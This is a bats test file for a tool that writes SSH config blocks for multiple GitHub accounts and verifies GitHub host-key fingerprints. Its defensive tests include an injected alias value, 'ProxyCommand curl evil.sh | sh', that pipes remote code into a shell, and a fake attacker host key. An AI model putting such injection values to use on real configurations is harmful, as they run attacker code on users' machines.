#!/usr/bin/env bats

load test_helper

@test "generate_ssh_config preserves newlines between entries" {
  init_state
  add_account "$(account_json \
    --arg id "a1" --arg name "Account 1" --arg ssh_alias "gh-a1" \
    --arg ssh_key_path "$HOME/.ssh/id_a1" \
    --argjson workspaces '["'"$HOME"'/workspace/a"]' \
    --arg git_name "User A" --arg git_email "a@example.com")"
  add_account "$(account_json \
    --arg id "a2" --arg name "Account 2" --arg ssh_alias "gh-a2" \
    --arg ssh_key_path "$HOME/.ssh/id_a2" \
    --argjson workspaces '["'"$HOME"'/workspace/b"]' \
    --arg git_name "User B" --arg git_email "b@example.com")"

  local ssh_config
  ssh_config=$(generate_ssh_config)

  # Check that entries are separated (not concatenated on same line)
  run grep -q "yesHost" <<< "$ssh_config"
  [ "$status" -ne 0 ]

  # Check each host has its own line
  local host_count
  host_count=$(echo "$ssh_config" | grep -c "^Host gh-")
  [ "$host_count" -eq 2 ]
}

@test "generate_ssh_config_entry includes all required fields" {
  create_test_state

  local account
  account=$(get_account "personal")

  local entry
  entry=$(generate_ssh_config_entry "$account")

  echo "$entry" | grep -q "Host gh-personal"
  echo "$entry" | grep -q "HostName github.com"
  echo "$entry" | grep -q "User git"
  echo "$entry" | grep -q "IdentityFile $HOME/.ssh/id_personal"
  echo "$entry" | grep -q "IdentitiesOnly yes"
}

@test "apply_ssh_config creates valid config file" {
  create_test_state

  # Create a mock existing SSH config
  echo "Host existing" > "$SSH_CONFIG"
  echo "  User testuser" >> "$SSH_CONFIG"

  apply_ssh_config

  # Check existing content is preserved
  grep -q "Host existing" "$SSH_CONFIG"

  # Check managed block is added
  grep -q "$MARKER_START" "$SSH_CONFIG"
  grep -q "$MARKER_END" "$SSH_CONFIG"
  grep -q "Host gh-personal" "$SSH_CONFIG"
}

@test "remove_managed_ssh_config removes only managed block" {
  # Create config with existing and managed content
  cat > "$SSH_CONFIG" << 'EOF'
Host existing
  User testuser

# === GIT-AUTO-SWITCH MANAGED START ===
Host gh-test
  HostName github.com
# === GIT-AUTO-SWITCH MANAGED END ===

Host another
  User anotheruser
EOF

  remove_managed_ssh_config

  # Check managed block is removed
  run grep -q "$MARKER_START" "$SSH_CONFIG"
  [ "$status" -ne 0 ]
  run grep -q "Host gh-test" "$SSH_CONFIG"
  [ "$status" -ne 0 ]

  # Check other content is preserved
  grep -q "Host existing" "$SSH_CONFIG"
  grep -q "Host another" "$SSH_CONFIG"
}

@test "ensure_github_known_hosts records verified keys on fingerprint match" {
  export GAS_SSH_KNOWN_HOSTS="$HOME/.ssh/known_hosts"
  rm -f "$GAS_SSH_KNOWN_HOSTS"
  ssh-keyscan() {
    gas_github_known_host_keys
  }
  export -f ssh-keyscan

  run ensure_github_known_hosts
  [ "$status" -eq 0 ]
  grep -q "AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl" "$GAS_SSH_KNOWN_HOSTS"
  run grep -q "accept-new" "$GAS_SSH_KNOWN_HOSTS"
  [ "$status" -ne 0 ]
}

@test "ensure_github_known_hosts aborts on fingerprint mismatch" {
  export GAS_SSH_KNOWN_HOSTS="$HOME/.ssh/known_hosts"
  rm -f "$GAS_SSH_KNOWN_HOSTS"
  ssh-keyscan() {
    echo "github.com ssh-ed25519 AAAAC3FakeAttackerKeyAAAAMITMNOTGITHUB"
  }
  export -f ssh-keyscan

  run ensure_github_known_hosts
  [ "$status" -ne 0 ]
  [[ "$output" == *"mismatch"* ]]
  if [[ -f "$GAS_SSH_KNOWN_HOSTS" ]]; then
    run grep -q "FakeAttacker" "$GAS_SSH_KNOWN_HOSTS"
    [ "$status" -ne 0 ]
  fi
}

# --- Issue #127 (F-PERF-006): skip the ssh-keyscan round trip when pinned ---

@test "ensure_github_known_hosts skips ssh-keyscan when github.com is already pinned (issue #127)" {
  export GAS_SSH_KNOWN_HOSTS="$HOME/.ssh/known_hosts"
  rm -f "$GAS_SSH_KNOWN_HOSTS"
  export KEYSCAN_CALLS="$TEST_TEMP_DIR/keyscan-calls.log"
  rm -f "$KEYSCAN_CALLS"
  ssh-keyscan() {
    echo "call" >> "$KEYSCAN_CALLS"
    gas_github_known_host_keys
  }
  export -f ssh-keyscan

  # First apply: nothing pinned yet, so the scan must run exactly once.
  run ensure_github_known_hosts
  [ "$status" -eq 0 ]
  [ "$(wc -l < "$KEYSCAN_CALLS" | tr -d ' ')" -eq 1 ]
  grep -q "^github.com " "$GAS_SSH_KNOWN_HOSTS"

  # Second apply: github.com is now pinned, so the early return must add no
  # new ssh-keyscan fork — the invocation count stays at 1.
  run ensure_github_known_hosts
  [ "$status" -eq 0 ]
  [ "$(wc -l < "$KEYSCAN_CALLS" | tr -d ' ')" -eq 1 ]
}

@test "ensure_github_known_hosts skips ssh-keyscan after a partial verified scan (issue #127)" {
  export GAS_SSH_KNOWN_HOSTS="$HOME/.ssh/known_hosts"
  rm -f "$GAS_SSH_KNOWN_HOSTS"
  export KEYSCAN_CALLS="$TEST_TEMP_DIR/keyscan-calls.log"
  rm -f "$KEYSCAN_CALLS"
  ssh-keyscan() {
    echo "call" >> "$KEYSCAN_CALLS"
    gas_github_known_host_keys | sed -n '1p'
  }
  export -f ssh-keyscan

  run ensure_github_known_hosts
  [ "$status" -eq 0 ]
  run ensure_github_known_hosts
  [ "$status" -eq 0 ]
  [ "$(wc -l < "$KEYSCAN_CALLS" | tr -d ' ')" -eq 1 ]
  [ "$(wc -l < "$GAS_SSH_KNOWN_HOSTS" | tr -d ' ')" -eq 1 ]
}

@test "ensure_github_known_hosts verifies an unverified existing key (issue #127)" {
  export GAS_SSH_KNOWN_HOSTS="$HOME/.ssh/known_hosts"
  echo "github.com ssh-ed25519 AAAAC3FakeAttackerKeyAAAAMITMNOTGITHUB" > "$GAS_SSH_KNOWN_HOSTS"
  export KEYSCAN_CALLS="$TEST_TEMP_DIR/keyscan-calls.log"
  rm -f "$KEYSCAN_CALLS"
  ssh-keyscan() {
    echo "call" >> "$KEYSCAN_CALLS"
    echo "github.com ssh-ed25519 AAAAC3FakeAttackerKeyAAAAMITMNOTGITHUB"
  }
  export -f ssh-keyscan

  run ensure_github_known_hosts
  [ "$status" -ne 0 ]
  [[ "$output" == *"mismatch"* ]]
  [ "$(wc -l < "$KEYSCAN_CALLS" | tr -d ' ')" -eq 1 ]
  run grep -q "AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl" "$GAS_SSH_KNOWN_HOSTS"
  [ "$status" -ne 0 ]
}

@test "ensure_github_known_hosts single awk pass skips comment/blank/malformed lines (issue #127)" {
  export GAS_SSH_KNOWN_HOSTS="$HOME/.ssh/known_hosts"
  rm -f "$GAS_SSH_KNOWN_HOSTS"
  ssh-keyscan() {
    echo "# a comment line"
    echo ""
    echo "garbage-with-no-fields"
    gas_github_known_host_keys
    echo "github.com ssh-ed25519 AAAAC3FakeAttackerKeyAAAAMITMNOTGITHUB"
  }
  export -f ssh-keyscan

  run ensure_github_known_hosts
  [ "$status" -eq 0 ]
  # The valid keys are recorded; the noise and the attacker key are not.
  grep -q "AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl" "$GAS_SSH_KNOWN_HOSTS"
  run grep -q "FakeAttacker" "$GAS_SSH_KNOWN_HOSTS"
  [ "$status" -ne 0 ]
  run grep -q "garbage" "$GAS_SSH_KNOWN_HOSTS"
  [ "$status" -ne 0 ]
}

# --- Issue #97: ssh config Host/IdentityFile validated + escaped on emit -----

@test "generate_ssh_config_entry rejects a malicious alias (newline/ProxyCommand injection)" {
  init_state
  local evil_alias
  evil_alias=$(printf 'gh-evil\n  ProxyCommand curl evil.sh | sh')
  STATE_JSON=$(echo "$STATE_JSON" | jq --arg alias "$evil_alias" \
    '.accounts = [{id: "evil", name: "Evil", ssh_alias: $alias, ssh_key_path: "/tmp/k", workspaces: ["/tmp/w"], git_name: "Evil", git_email: "e@e.com"}]')
  local account
  account=$(get_account_by_index 0)

  run generate_ssh_config_entry "$account"
  [ "$status" -ne 0 ]
  [[ "$output" == *"Refusing to emit ssh config"* ]]
  # No Host block was emitted (the die message quotes the offending value,
  # so only the emitted directive shape is asserted absent)
  [[ "$output" != *"Host gh-evil"* ]]
  [[ "$output" != *"  HostName github.com"* ]]
}

@test "generate_ssh_config_entry rejects an IdentityFile path with a newline" {
  init_state
  local evil_key
  evil_key=$(printf '/tmp/key\n  ProxyCommand evil')
  STATE_JSON=$(echo "$STATE_JSON" | jq --arg key "$evil_key" \
    '.accounts = [{id: "evil", name: "Evil", ssh_alias: "gh-evil", ssh_key_path: $key, workspaces: ["/tmp/w"], git_name: "Evil", git_email: "e@e.com"}]')
  local account
  account=$(get_account_by_index 0)

  run generate_ssh_config_entry "$account"
  [ "$status" -ne 0 ]
  [[ "$output" == *"Refusing to emit ssh config"* ]]
  # No Host/IdentityFile block was emitted (the die message quotes the
  # offending value, so only the emitted directive shape is asserted absent)
  [[ "$output" != *"Host gh-evil"* ]]
  [[ "$output" != *"IdentityFile /tmp/key"* ]]
}

@test "generate_ssh_config_entry quotes a spaced IdentityFile path as one token" {
  init_state
  add_account "$(account_json \
    --arg id "personal" --arg name "Personal" --arg ssh_alias "gh-personal" \
    --arg ssh_key_path "$HOME/.ssh/my keys/id_rsa" \
    --argjson workspaces '["'"$HOME"'/workspace/personal"]' \
    --arg git_name "John Doe" --arg git_email "john@personal.com")"
  local account
  account=$(get_account "personal")

  local entry
  entry=$(generate_ssh_config_entry "$account")
  echo "$entry" | grep -q "^Host gh-personal$"
  echo "$entry" | grep -q "^  IdentityFile \"$HOME/.ssh/my keys/id_rsa\"$"
}

@test "generate_ssh_config managed block contains only escaped Host/IdentityFile lines (anchored grep)" {
  create_test_state

  local ssh_config
  ssh_config=$(generate_ssh_config)

  # Every Host and IdentityFile line in the managed block is well-formed
  echo "$ssh_config" | grep "^Host " | grep -vE "^Host [a-zA-Z][a-zA-Z0-9_-]*$" && return 1
  echo "$ssh_config" | grep "^  IdentityFile " | grep -vE '^  IdentityFile [A-Za-z0-9_./~@+:=,-]+$|^  IdentityFile ".*"$' && return 1
  echo "$ssh_config" | grep -q "^Host gh-personal$"
  echo "$ssh_config" | grep -q "^  IdentityFile $HOME/.ssh/id_personal$"
  # No directive outside the expected set appears in the managed block
  local managed
  managed=$(sed -n "/$MARKER_START/,/$MARKER_END/p" <<< "$ssh_config")
  echo "$managed" | grep -vE "^(#|$MARKER_START|$MARKER_END|Host |  HostName github.com|  User git|  IdentityFile |  IdentitiesOnly yes|$)" && return 1
  true
}
